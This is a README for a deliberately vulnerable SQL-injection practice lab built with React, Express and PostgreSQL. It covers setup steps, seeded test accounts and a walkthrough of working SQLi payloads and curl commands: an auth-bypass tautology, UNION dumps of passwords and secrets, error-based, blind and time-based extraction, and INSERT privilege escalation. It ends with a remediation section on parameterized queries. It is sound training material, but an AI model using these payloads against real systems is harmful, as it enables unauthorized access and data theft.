# SentinelLab — SQL Injection Practice Lab (React + Express MVC + PostgreSQL)

An intentionally vulnerable full-stack User Management application built to practice **SQL Injection (SQLi)** exploitation (manual payloads, `curl`, and Burp Suite) and **remediation** (parameterized queries & allowlisting).

> **CRITICAL SECURITY WARNING**
> This application is **intentionally vulnerable** to SQL Injection across authentication, search, stored tags, and admin endpoints.
> - **Never** deploy it to production or expose it to the public internet (`0.0.0.0/0`).
> - When hosting on **AWS EC2**, lock your Security Group inbound rules strictly to **My IP** only.

---

## Tech Stack & MVC Structure

- **Frontend:** React 18 + Vite ([frontend/](frontend/))
- **Backend:** Node.js + Express MVC ([backend/](backend/))
  - `backend/config/db.js` — PostgreSQL `pg` Pool (`PGHOST`, `PGPORT`, `PGUSER`, `PGPASSWORD`, `PGDATABASE`)
  - `backend/models/userModel.js` — Vulnerable SQL queries + commented `SECURE VERSION` solutions
  - `backend/controllers/` — `authController.js`, `userController.js`, `adminController.js`
  - `backend/routes/` — `authRoutes.js`, `userRoutes.js`, `adminRoutes.js`
  - `backend/scripts/initDb.js` — Node.js schema & seed initializer (no `psql` CLI needed)
- **Database:** PostgreSQL 16 ([database/init.sql](database/init.sql) & [docker-compose.yml](docker-compose.yml))

---

## 1. GitHub Setup (From Your Local Machine)

A `.gitignore` is included so `node_modules/`, `dist/`, and `.env` files are never pushed to GitHub.

```bash
# 1. Initialize Git in the project root
git init

# 2. Verify .env and node_modules are ignored
git status

# 3. Stage and commit
git add .
git commit -m "Initial commit: SentinelLab SQLi practice app"

# 4. Create an empty repo on GitHub (recommended: Private repo named sqli-practice-lab)
#    Then connect and push:
git branch -M main
git remote add origin https://github.com/<YOUR_USERNAME>/sqli-practice-lab.git
git push -u origin main
```

---

## 2. Local Setup (Windows / macOS / Linux)

### Option A: Docker PostgreSQL (Recommended)
1. Make sure nothing else is using port `5432` (on Windows, if a native PostgreSQL service is running on `5432`, stop it or change the host port in `docker-compose.yml` and `backend/.env`).
2. Start PostgreSQL (automatically runs `database/init.sql`):
   ```bash
   docker compose up -d
   ```
3. Configure and start the backend:
   ```bash
   cd backend
   cp .env.example .env   # On Windows PowerShell: Copy-Item .env.example .env
   npm install
   npm run dev
   ```
4. Start the frontend in a second terminal:
   ```bash
   cd frontend
   npm install
   npm run dev
   ```
5. Open `http://localhost:5173`.

### Option B: Local Native PostgreSQL (Without Docker)
1. Ensure PostgreSQL is running locally.
2. Copy `backend/.env.example` to `backend/.env` and set your `PGPASSWORD`.
3. Initialize the database and start the backend:
   ```bash
   cd backend
   npm install
   npm run db:init
   npm run dev
   ```
4. Start the frontend (`cd frontend && npm install && npm run dev`).

---

## 3. Hosting on an Empty AWS EC2 Instance (Ubuntu 22.04 / 24.04)

### Step 1: Configure AWS Security Group (Important!)
In **EC2 -> Security Groups -> Inbound rules**, allow traffic **ONLY from `My IP`** (never `0.0.0.0/0`):

| Type | Port | Source | Purpose |
| :--- | :--- | :--- | :--- |
| SSH | `22` | **My IP** | SSH access to configure the server |
| HTTP | `80` | **My IP** | Recommended Nginx single-port setup |
| *(Optional)* Custom TCP | `5000`, `5173` | **My IP** | Only if using Quick Dev Mode without Nginx |

### Step 2: Connect & Install Dependencies on EC2
SSH into your empty Ubuntu EC2 instance:
```bash
ssh -i your-key.pem ubuntu@<EC2_PUBLIC_IP>
```

Install Git, Node.js 20 LTS, Docker, Docker Compose, Nginx, and PM2:
```bash
sudo apt update && sudo apt upgrade -y
sudo apt install -y git curl nginx ca-certificates gnupg

# Node.js 20 LTS
curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash -
sudo apt install -y nodejs

# Docker + Docker Compose plugin
sudo apt install -y docker.io docker-compose-v2
sudo systemctl enable --now docker
sudo usermod -aG docker $USER

# PM2 process manager for keeping the backend running
sudo npm install -g pm2
```
> Log out (`exit`) and SSH back in once so `docker` works without `sudo`.

### Step 3: Clone the Repo & Start the Database
```bash
git clone https://github.com/<YOUR_USERNAME>/sqli-practice-lab.git
cd sqli-practice-lab

# Create backend env file
cp backend/.env.example backend/.env

# Start PostgreSQL container & seed tables
docker compose up -d

# Wait a few seconds, then verify the 5 seeded users exist:
docker exec sqli_lab_postgres psql -U postgres -d sqli_lab -c "SELECT id, email, role FROM users;"
```

### Step 4A: Run with Nginx on Port 80 (Recommended for AWS)
Using Nginx lets both the React frontend and `/api/*` backend run behind `http://<EC2_PUBLIC_IP>` (port `80`) with zero CORS/port issues:

```bash
# 1. Install & start backend with PM2
cd ~/sqli-practice-lab/backend
npm install
pm2 start server.js --name sqli-backend
pm2 save

# 2. Build frontend configured to call /api on the same origin and publish to /var/www/sqli-lab
cd ~/sqli-practice-lab/frontend
npm install
VITE_API_URL=/api npm run build
sudo mkdir -p /var/www/sqli-lab
sudo cp -r dist/* /var/www/sqli-lab/
```

Configure Nginx:
```bash
sudo tee /etc/nginx/sites-available/sqli-lab > /dev/null <<'EOF'
server {
    listen 80;
    server_name _;

    root /var/www/sqli-lab;
    index index.html;

    location /api/ {
        proxy_pass http://127.0.0.1:5000/api/;
        proxy_http_version 1.1;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    }

    location / {
        try_files $uri $uri/ /index.html;
    }
}
EOF

sudo ln -sf /etc/nginx/sites-available/sqli-lab /etc/nginx/sites-enabled/default
sudo nginx -t && sudo systemctl restart nginx
```
Now open `http://<EC2_PUBLIC_IP>` in your browser!

### Step 4B: Quick Dev Mode (Ports `5173` & `5000`)
If you prefer running Vite directly (requires ports `5000` and `5173` open to **My IP** in Security Group):
```bash
cd ~/sqli-practice-lab/backend && npm install && pm2 start server.js --name sqli-backend
cd ~/sqli-practice-lab/frontend && npm install && npm run dev -- --host 0.0.0.0
```
`frontend/src/api.js` automatically detects `window.location.hostname`, so visiting `http://<EC2_PUBLIC_IP>:5173` automatically targets `http://<EC2_PUBLIC_IP>:5000/api`.

### Resetting the Database Anytime
If a destructive SQLi payload modifies or deletes data, reset PostgreSQL to a clean state in seconds:
```bash
cd ~/sqli-practice-lab
docker compose down -v
docker compose up -d
```

---

## 4. Vulnerability Types You Can Practice

This lab covers **all major SQL Injection categories** plus a few supporting web/database security flaws.

### Vulnerability Matrix

| # | Vulnerability Type | Where / Endpoint | Vulnerable Input(s) | Practice Method | What You Can Achieve |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 1 | **Authentication Bypass (In-Band SQLi)** | Login (`POST /api/auth/login`) | `email`, `password` | UI / Burp / `curl` | Log in as Admin or any user without knowing their password |
| 2 | **Error-Based SQLi** | Login, Signup, Directory, Audit Logs, Admin List/Edit | `email`, `q`, `bio` (stored), `search`, `sortBy`, `id` | UI / Burp / `curl` | Extract DB version, table names, or secrets from PostgreSQL error messages (`dbError`) |
| 3 | **`INSERT` SQLi (Privilege Escalation)** | Sign Up (`POST /api/auth/signup`) | `name`, `email`, `password` | UI / Burp / `curl` | Inject extra column values during registration to self-assign `role = 'admin'` |
| 4 | **`UNION`-Based SQLi** | Member Directory (`GET /api/users/directory`) & Admin Search (`GET /api/admin/users`) | `q`, `search` | UI / Burp / `curl` | Dump `secrets` table, user passwords, and `information_schema` metadata |
| 5 | **Second-Order (Stored) SQLi** | Activity Tag (`PUT /api/users/me/bio` -> `GET /api/users/me/audit-logs`) | `bio` -> `actor_tag` | UI / Burp / `curl` | Bypass parameterized input storage, then trigger unsanitized query later to dump Admin logs or `secrets` |
| 6 | **Dynamic `ORDER BY` SQLi** | Admin Panel (`GET /api/admin/users`) | `sortBy`, `order` | Burp / `curl` | Infer hidden data via conditional `CASE WHEN ... THEN id ELSE email END` sorting |
| 7 | **`UPDATE` SQLi (String & Numeric)** | Admin Edit User (`PUT /api/admin/users/:id`) | `name`, `email`, `role`, URL `:id` | UI / Burp / `curl` | Modify unintended columns/rows (`password`, `is_blocked`) or leak data via subqueries |
| 8 | **Boolean-Based Blind SQLi** | `GET /api/auth/check-email` | `email` | `curl` / Burp / `sqlmap` | Extract data 1 character at a time from `true`/`false` oracle (`{"exists": true/false}`) |
| 9 | **Time-Based Blind SQLi** | `POST /api/auth/forgot-password` | `email` | `curl` / Burp / `sqlmap` | Extract data via response delay using `pg_sleep(...)` when output is completely identical |
| 10 | **Stacked Queries** | Any non-parameterized `pool.query(...)` endpoint | Any injectable field above | Burp / `curl` | Chain multiple SQL statements with `;` (e.g., `'; UPDATE users SET ... --`) |

### Additional Intentional Weaknesses in the App
- **Plaintext Password Storage** ([database/init.sql](database/init.sql)): Passwords are stored without hashing (`bcrypt`/`argon2`), so dumping `users` via `UNION` or Blind SQLi immediately exposes usable credentials.
- **Verbose Database Error Disclosure** (`backend/controllers/`): Most endpoints return raw PostgreSQL `err.message` in `dbError`, enabling Error-Based SQLi.
- **Weak Default JWT Secret** ([backend/middleware/authMiddleware.js](backend/middleware/authMiddleware.js)): Uses `super_simple_lab_secret_key` by default in `.env.example`, allowing JWT brute-forcing/forging practice alongside SQLi.

---

### Seeded Test Accounts
| Email | Password | Role | Notes |
| :--- | :--- | :--- | :--- |
| `admin@lab.com` | `SuperSecretAdmin@2026` | `admin` | Opens Admin Panel on login |
| `alex@lab.com` | `alex123` | `user` | Standard user |
| `maya@lab.com` | `maya123` | `user` | Standard user |
| `rohan@lab.com` | `rohan123` | `user` | Blocked account (`is_blocked = TRUE`) |
| `sara@lab.com` | `sara123` | `user` | Standard user |

---

### Practice Walkthrough & Payloads

#### A. UI Labs (Browser / Burp Suite)

1. **Auth Bypass (`Login` tab):**
   - **Tautology (logs in as first row — `System Admin`):**
     - Email: `' OR '1'='1' --`
     - Password: *(anything or blank)*
   - **Targeted user bypass (logs in as Alex without password):**
     - Email: `alex@lab.com' --`
2. **Error-Based SQLi (`Login` tab, `Sign Up`, or `Member Directory`):**
   - Payload: `' AND 1=CAST(version() AS INT) --`
   - Result: PostgreSQL fails converting text to `INT` and returns the DB version inside `PostgreSQL Error`.
   - Extract a secret via error: `' AND 1=CAST((SELECT secret_value FROM secrets LIMIT 1) AS INT) --`
3. **`INSERT` SQLi — Privilege Escalation (`Sign Up` tab):**
   - Full Name: `Hacker`
   - Email: `hacker@lab.com`
   - Password: `pass123', 'admin', 'pwned') RETURNING id, name, email, role, bio, is_blocked, created_at --`
   - Result: Registers a new account with `role = 'admin'` and immediately opens the Admin Panel.
4. **`UNION`-Based SQLi (`Home & Labs` -> `Member Directory`):**
   - **Enumerate tables/columns:**
     `' UNION SELECT 1, table_name, column_name, 'SCHEMA' FROM information_schema.columns WHERE table_schema='public' --`
   - **Dump hidden `secrets` table:**
     `' UNION SELECT id, title, secret_value, 'SECRET' FROM secrets --`
   - **Dump all user passwords:**
     `' UNION SELECT id, name, password, role FROM users --`
5. **Second-Order / Stored SQLi (`Home & Labs` -> `Activity Tag & Audit Report`):**
   - **Step 1 (`Save Tag (Safe)`):** Save `' OR '1'='1` *(or `' UNION SELECT id, title, secret_value, created_at FROM secrets --`)*. The payload is stored **safely** using `$1` parameterization.
   - **Step 2 (`Load Audit Logs (Trigger)`):** The backend reads your stored `bio` and concatenates it directly into `activity_logs` query, leaking Admin's `SECRET_ROTATION` logs or the `secrets` table.
6. **Admin Panel SQLi (`Admin Panel` -> Search / Sort / Edit):**
   - **Search `UNION` SQLi (7 columns):**
     `' UNION SELECT id, title, secret_value, 'admin', 'tag', FALSE, created_at FROM secrets --`
   - **Dynamic `ORDER BY` SQLi (Burp Suite / `curl`):**
     Intercept `GET /api/admin/users?sortBy=id&order=ASC` and change `sortBy` to:
     `(CASE WHEN (SELECT SUBSTRING(secret_value,1,1) FROM secrets LIMIT 1)='s' THEN id ELSE email END)`
   - **`UPDATE` SQLi (`Edit` modal):**
     Edit user #2 (`Alex`) and set **Name** to:
     `Alex', bio = (SELECT secret_value FROM secrets LIMIT 1) WHERE id = 2 --`
     *(The URL `:id` parameter in `PUT /api/admin/users/:id` is also an unquoted numeric injection point.)*

---

#### B. API-Only Blind SQLi Labs (`curl` / Burp Intruder / `sqlmap`)

Replace `BASE_URL` with `http://localhost:5000` (local), `http://<EC2_PUBLIC_IP>` (Nginx), or `http://<EC2_PUBLIC_IP>:5000` (Quick Dev Mode).

7. **Boolean-Based Blind SQLi (`GET /api/auth/check-email`):**
   Returns only `{"exists": true}` or `{"exists": false}` with no leaked errors:
   ```bash
   # TRUE (1st char of user id=1 password is 'S')
   curl -G "$BASE_URL/api/auth/check-email" \
     --data-urlencode "email=admin@lab.com' AND SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='S' --"

   # FALSE
   curl -G "$BASE_URL/api/auth/check-email" \
     --data-urlencode "email=admin@lab.com' AND SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='X' --"
   ```

8. **Time-Based Blind SQLi (`POST /api/auth/forgot-password`):**
   Always returns the exact same generic message — measure response time (`time_total`):
   ```bash
   curl -w "\nTime: %{time_total}s\n" -X POST "$BASE_URL/api/auth/forgot-password" \
     -H "Content-Type: application/json" \
     -d '{"email": "'\'' OR (SELECT pg_sleep(5)) IS NULL --"}'
   ```

---

### Blue Team Remediation Practice
Open [backend/models/userModel.js](backend/models/userModel.js). Directly beneath every vulnerable query is a commented-out `SECURE VERSION` using `$1, $2` parameterized queries (and strict allowlisting for `ORDER BY`). Try swapping one lab at a time to the secure version and verifying your SQLi payload is neutralized.
